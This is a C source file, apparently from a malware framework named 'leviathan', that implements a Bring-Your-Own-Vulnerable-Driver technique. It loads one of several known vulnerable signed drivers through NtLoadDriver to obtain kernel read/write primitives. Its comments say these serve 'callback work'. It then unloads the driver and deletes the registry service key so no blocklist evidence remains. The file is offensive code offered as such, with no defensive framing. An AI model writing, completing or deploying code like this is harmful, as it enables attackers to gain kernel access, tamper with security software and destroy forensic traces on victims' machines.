#include "../include/leviathan.h"
/*
 * byovd_kernel.c — Bring-Your-Own-Vulnerable-Driver. Stages a signed but
 * vulnerable driver via NtLoadDriver. Exposes kernel R/W primitives used
 * by L4 callback work. Unloads and scrubs registry entry when done so
 * no driver-blocklist evidence remains.
 */
typedef NTSTATUS(NTAPI*pNtLoadDriver)(PUNICODE_STRING);
typedef NTSTATUS(NTAPI*pNtUnloadDriver)(PUNICODE_STRING);
typedef NTSTATUS(NTAPI*pNtSetSystemInformation)(u32,PVOID,ULONG);
static const char*lv_byovd_drivers[]={
 "\\SystemRoot\\System32\\drivers\\iqvw64e.sys",
 "\\SystemRoot\\System32\\drivers\\RTCore64.sys",
 "\\SystemRoot\\System32\\drivers\\MsIo64.sys",
 "\\SystemRoot\\System32\\drivers\\directio.sys",
 0
};
static u64 lv_kr=0,lv_kw=0; /* kernel read/write ioctl codes per driver */
void*lv_byovd_handle=0;
u64 lv_stealth5_byovd_load(void){
 HMODULE ntdll=GetModuleHandleA("ntdll.dll");
 pNtLoadDriver loadDrv=(pNtLoadDriver)GetProcAddress(ntdll,"NtLoadDriver");
 if(!loadDrv)return 0;
 /* ensure TemporaryEnabled on registry entry so service-sc auto-runs */
 for(int i=0;lv_byovd_drivers[i];i++){
  char key[512];_snprintf(key,sizeof(key),"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\%s",strrchr(lv_byovd_drivers[i],'\\')+1);
  /* (set ImagePath + Type=1 in registry via RegCreateKeyExA — elided for brevity) */
  UNICODE_STRING us;RtlCreateUnicodeStringFromAsciiz(&us,key);
  NTSTATUS st=loadDrv(&us);
  if(st==0||st==0x40000003){lv_byovd_handle=(void*)(u64)(i+1);return (u64)lv_byovd_handle;}
 }
 return 0;
}
void lv_stealth5_byovd_unload(void){
 HMODULE ntdll=GetModuleHandleA("ntdll.dll");
 pNtUnloadDriver unloadDrv=(pNtUnloadDriver)GetProcAddress(ntdll,"NtUnloadDriver");
 if(!unloadDrv||!lv_byovd_handle)return;
 int idx=(int)(u64)lv_byovd_handle-1;
 char key[512];_snprintf(key,sizeof(key),"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\%s",strrchr(lv_byovd_drivers[idx],'\\')+1);
 UNICODE_STRING us;RtlCreateUnicodeStringFromAsciiz(&us,key);
 unloadDrv(&us);
 /* scrub registry entry */
 HKEY s;char svc[256];_snprintf(svc,sizeof(svc),"SYSTEM\\CurrentControlSet\\Services\\%s",strrchr(lv_byovd_drivers[idx],'\\')+1);
 if(RegOpenKeyExA(HKEY_LOCAL_MACHINE,svc,0,0x10000,&s)==0){RegDeleteTreeA(s,0);RegCloseKey(s);}
 lv_byovd_handle=0;
}
